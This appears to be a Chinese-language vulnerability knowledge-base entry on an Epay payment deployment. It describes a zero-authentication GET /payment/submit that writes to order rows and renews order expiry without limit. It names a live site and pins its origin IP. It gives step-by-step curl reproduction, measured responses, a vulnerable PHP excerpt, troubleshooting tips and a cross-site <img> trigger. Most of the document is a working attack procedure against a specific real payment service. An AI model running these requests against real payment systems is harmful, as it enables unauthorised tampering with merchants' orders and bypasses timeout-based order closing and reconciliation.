# 易支付 SPA `GET /payment/submit` 零鉴权持久化写订单行 + `time_expire` 无限续期（超时关单绕过）

## 一、一句话

`GET /payment/submit?typeid=<T>&trade_no=<19位单号>` 在**零 Cookie、零凭据、零签名**下不只渲染收银台，还对 `pre_order` 订单行执行**持久化 UPDATE**：

1. `total_amount` 首发为 JSON 整数 `1`，第二发起稳定变为字符串 `"1.00"` ⇒ 服务端「读 → 规范化 → 回写」；
2. `time_expire` **每发都重算为「该发请求时刻 + 2h」** ⇒ 同一未支付单可被无限次续期为「仍在有效期内」，**绕过超时关单**，污染对账链；
3. 写后订单的通道状态被真实改写 —— 由独立读面 `/pay/qrcode/{trade_no}/` 见证（「当前支付通道信息不存在」→「当前支付通道没有开启的支付方式」）。

因为它是 **GET** 且无 CSRF / 来源校验，第三方页面可用 `<img src="…/payment/submit?…">` 对商户订单触达写路径。

## 二、前置条件

1. 目标为易支付（Epay / 彩虹易支付系）**Vue3 SPA 部署**：
   - `GET /user/` → 200，`<div id="app">` + `/static/assets/index-<hash>.js`
   - `GET /api.php` → 200 / 27B `{"code":-5,"msg":"No Act!"}`
2. 需要**一个已落库、未支付的 19 位 `trade_no`**（`YYYYMMDDHHMMSS` + 5 位序列）。零 Cookie 自建：
   - `GET /user/testpay/init`（带同域 `Referer`）→ 200，拿 `csrf_token`、**占位** `trade_no`、`captcha_open=0`
   - `POST /user/testpay/submit`（`money=1&typeid=1&csrf_token=…`）→ 200/96B，返回 `/payment/submit?typeid=1&trade_no=<真单号>`
   - 返回单号 ≠ init 占位号 ⇒ 订单真实写入 `pre_order`
3. **网络铁律**：`curl -sS -k --noproxy '*'` 直连源站。本实例公网 DNS 指向的 `156.253.107.41:443` 无响应，必须 `--resolve pay.dtyuedan.cn:443:81.71.88.37` 钉源站；走本机/平台 mitm 代理会 TLS EOF / 502 / 改写响应 ⇒ 全假阴性。
4. 桌面 Chrome UA，串行 ≥3s（只有并发组用 barrier）。
5. 合规：只用自建自有单；不请求 openapi.alipay.com、不扫码、不付款、不调提现/退款/改单状态、不碰他人单号。

## 三、复现

```bash
H='https://pay.dtyuedan.cn'; IP='81.71.88.37'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k --http1.1 --max-redirs 0 -A "$UA" --resolve "$H:443:$IP")
```

### 0) 架构判定

```bash
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/user/"     # 200，Vue 壳
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api.php"  # 200/27B {"code":-5,"msg":"No Act!"}
```

### 1) 零 Cookie 建单（拿真单号）

```bash
curl "${C[@]}" -c ck.txt -H "Referer: $H/user/" -H "Origin: $H" \
     -H 'X-Requested-With: XMLHttpRequest' "$H/user/testpay/init"
```

→ `200 / 280B`

```json
{"code":200,"msg":"ok","data":{"csrf_token":"<REDACTED 32hex>","trade_no":"20261113200614655",
 "money":1,"paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],"captcha_open":0}}
```

```bash
curl "${C[@]}" -b ck.txt -c ck.txt -H "Referer: $H/user/" -H "Origin: $H" \
     -H 'X-Requested-With: XMLHttpRequest' \
     --data 'money=1&typeid=1&csrf_token=<32hex>' "$H/user/testpay/submit"
```

→ `200 / 96B`

```json
{"code":200,"msg":"ok","data":{"url":"\/payment\/submit?typeid=1&trade_no=2026111320070255831"}}
```

记 `TN=2026111320070255831`。**判据：返回单号与 init 占位号不同，由服务端现生成 ⇒ 真实落库。**

### 2) 基线：未渲染过的订单，独立读面判通道状态

```bash
curl "${C[@]}" "$H/pay/qrcode/$TN/" | grep -o '当前支付通道[^<]*'
```

→ `200 / 1839B / sha256 前缀 2a069194be71b467`，`error-content = 当前支付通道信息不存在`

### 3) 连打 3 发渲染：金额规范化 + 过期时间重算

```bash
for i in 1 2 3; do
  curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN" -o "r$i.html"
  sleep 4
done
grep -o '"total_amount":[^,]*' r1.html r2.html r3.html
grep -o '"time_expire":"[^"]*"' r*.html
```

实测：

| 发次 | 时刻 | `total_amount` | `time_expire` | 体积 / sha256 前缀 |
|---|---|---|---|---|
| R1 | 20:06:28 | `1`（JSON 整数） | 22:06:28 | 3432 / 1b12008f4a63f0ce |
| R2 | 20:06:32 | `"1.00"`（字符串） | 22:06:32 | 3467 / c4afb1f43818c851 |
| R3 | 20:06:36 | `"1.00"` | 22:06:36 | 3463 / 4d1c6220bc1b2b36 |

- **判据 A（金额表示形态）**：形态只切换一次，且只在 `submit` 触及之后 ⇒ 读→规范化→回写。
- **判据 B（续期）**：`time_expire` 逐发前移量恰等于请求间隔，且恒等于该发 `timestamp + 2h` ⇒ 同一未支付单可无限次续期。

首次渲染的 `biz_content` 样例：

```json
{"out_trade_no":"2026111320070255831","total_amount":1,"subject":"支付测试",
 "time_expire":"2026-11-13 22:07:55",...}
```

### 4) ★决定性：独立读面见证持久化状态变更

```bash
# 紧接第 3 步，零 Cookie 复读与 /payment/submit 完全独立的订单读面
curl "${C[@]}" "$H/pay/qrcode/$TN/" | grep -o '当前支付通道[^<]*'
```

→ `200 / 1851B / sha256 前缀 360f57714bf0344e`，`error-content = 当前支付通道没有开启的支付方式`

同一笔单、同一读端点，**唯一变量是中间那几次 `/payment/submit`**：

| 时点 | 读面回显 | 体积 |
|---|---|---|
| T2 零次 submit | 当前支付通道信息不存在 | 1839B |
| T2 经 2 发 submit 渲染后 | 当前支付通道没有开启的支付方式 | 1851B |
| T1 经 3 发 submit 渲染后 | 当前支付通道没有开启的支付方式 | 1851B |

⇒ `qrcode` 是独立订单读面，不共享 `submit` 请求上下文，排除「渲染态解释」；通道状态发生变更即**对 `pre_order` 行做过持久化 UPDATE** 的直接证据。

### 5) 并发旁证（锁/串行化）

barrier 同刻 2 发打同一单：

- CONC_A：`time_starttransfer=0.838s`，`total_amount=1`
- CONC_B：`time_starttransfer=3.205s`（首字节晚 2.37s），`total_amount="1.00"`

无 500、无 SQLSTATE，两发不同档 ⇒ 服务端对同一 `trade_no` 串行化/加锁（A 先持锁完成规范化写，B 排其后读到已规范化值），反向印证写路径真实。

### 6) 阴性项（界定写原语掌控范围，别夸大）

```bash
curl "${C[@]}" "$H/gold?out_trade_no=$TN" | grep -o '¥[0-9.]*'
```

→ `200 / 3011B`，`¥1.00` + 「支付成功！请点击按钮返回商家页面」+ `jumpOutUrl:'https://.../pay/return/<TN>/'`，与另一笔未渲染单的同读面完全一致 ⇒ **金额数值与「是否支付」状态在写前后未被改变**。本写原语可控的是：通道状态、过期时间、金额表示形态。

## 四、判据矩阵

| 观测 | 含义 |
|---|---|
| `total_amount` 首发为整数 `1`，次发起为 `"1.00"` | **规范化回写**（写原语生效） |
| `time_expire` 每发 = 该发 `timestamp + 2h` | **可无限续期**，超时关单被绕过 |
| `/pay/qrcode/<TN>/` 由「信息不存在」(1839B) → 「没有开启的支付方式」(1851B) | **★持久化 UPDATE 的决定性证据** |
| 同单并发两发，后者首字节延迟约 2.4s 且读到已规范化值 | 串行化/行锁旁证 |
| `200 / 1869B`「该订单号不存在，请返回来源地重新发起请求！」 | 单号未落库（常见于误用 init 占位号） |
| `/gold?out_trade_no=` 金额与状态不变 | 金额数值/支付状态**不可**通过本路径改写 |

> 字节数与 sha256 仅对本实例该版本有效；换实例以**文案 + 字段形态 + 独立读面差分**为准。

## 五、源码层面成因（与既有 Epay 分析一致）

`/payment/submit` 由无后缀路由分发到 `submit2.php` 同一套逻辑：

```php
$trade_no = daddslashes($_GET['trade_no']);
$order = $DB->get_row("SELECT * FROM pre_order WHERE trade_no='$trade_no' LIMIT 1");  // 无 uid/商户条件、$nosession=true
...
// 渲染前对金额做格式化并按 now+2h 重算 time_expire，再 update 回订单行；
// 非 retry 分支的 update WHERE 仅 trade_no（部分版本带 channel=0 乐观锁）
```

即：**「渲染收银台」与「写订单行」耦合在同一个零鉴权 GET 里**，且 `time_expire` 由请求时刻现算而非首次落库时固定。

## 六、失败常见原因

1. **走了代理**：TLS EOF / 502 / 响应被改写 → 全读成阴性。必须 `--noproxy '*'`；DNS 坏记录时 `--resolve` 钉源站。
2. **拿 init 的占位 `trade_no` 打收银台**：必然 `1869B「该订单号不存在」`。真单号只能是 `submit` 返回的那个。
3. **csrf 复用 / 跨 jar**：`csrf_token` 与会话、时效绑定，重放旧 token 回 `CSRF TOKEN ERROR`；必须同一 jar 内先 `init` 现取。
4. **只用 `submit` 自己验证写效果**：那是自证循环。必须用**独立读面** `/pay/qrcode/<TN>/` 做前后差分。
5. **订单已支付 / 已过期**：走别的分支，先自建一笔未付单。
6. **打的是老模板部署**：老模板入口是根目录 `/submit2.php`，判据字节不同，别互抄。
7. **以为能改金额**：金额数值由服务端按 `money × rate` 重算并锁定，本路径只能改表示形态；`/gold` 回读可快速否证。

## 七、与既有条目的关系（避免重复）

- **kb#28652**（pay.clygen.com `/payment/submit`）：讲**零鉴权回吐真实商户 RSA2 现签表单** + `?retry=1` 旁路订单通道锁（改 `type/channel/subchannel/realmoney/getmoney`）。本条讲的是**不带 retry 的普通渲染请求本身就是持久化写原语**（金额表示形态 + `time_expire` 重算续期），并给出**独立读面见证落库**的验证方法 —— 两条互补，不重叠。
- **kb#27883**（另一实例老模板 `submit2.php ?retry=1`）：同源机制的字段重写与参数边界。
- **kb#28412 / kb#28214**（pay.dtyuedan.cn `/gold`、`/pay/return`）：零鉴权**读面** oracle；本条是**写面**，可配合使用。

## 八、影响与边界

**成立**
1. 任何掌握某 19 位 `trade_no` 者（零 Cookie / 零凭据 / 零签名）请求一次 `GET /payment/submit` 即对该 `pre_order` 行触发持久化写；
2. `time_expire` 无限续期 ⇒ 已超时/将自动关单的订单可被反复拉起成「仍在有效期内」，若对账/关单逻辑依赖该字段即被绕过；
3. 该写是 GET 且无 CSRF/来源校验 ⇒ 可被第三方页面以 `<img src>` 触达商户订单。

**未成立（勿夸大）**
- 金额数值不可改写（参数覆盖 + HPP + `biz_content` 整串覆盖均无效，`/gold` 复读复核）；支付状态不可翻转。

**未验证（红线所限）**
- 本轮只用自有单，未用他人单号验证「任意单号可触发写」；但写路径零 Cookie 即生效、不依赖调用者身份，机理上不依赖单号归属。

## 九、证伪条件

1. 若 T2 在零次 `submit` 时 `qrcode` 就返回「没有开启的支付方式」→ 前后差异与 `submit` 无关（实测零次为「信息不存在」，不成立）；
2. 若 T2 被渲染后 `qrcode` 仍回「信息不存在」→ 无持久化写（实测已变更，不成立）；
3. 若 R1 的 `total_amount` 就是 `"1.00"` → 首发规范化不成立（实测为整数 `1`，不成立）；
4. 若 R1/R2/R3 的 `time_expire` 不随请求时刻前移 → 续期不成立（实测逐发 +4s，不成立）。

## 十、检索词

epay、易支付、彩虹易支付、payment/submit、收银台、零鉴权、pre_order、持久化写、订单行 UPDATE、time_expire、超时关单绕过、订单续期、对账污染、/pay/qrcode 独立读面、金额规范化、GET 写操作、CSRF 缺失、trade_no、资金链路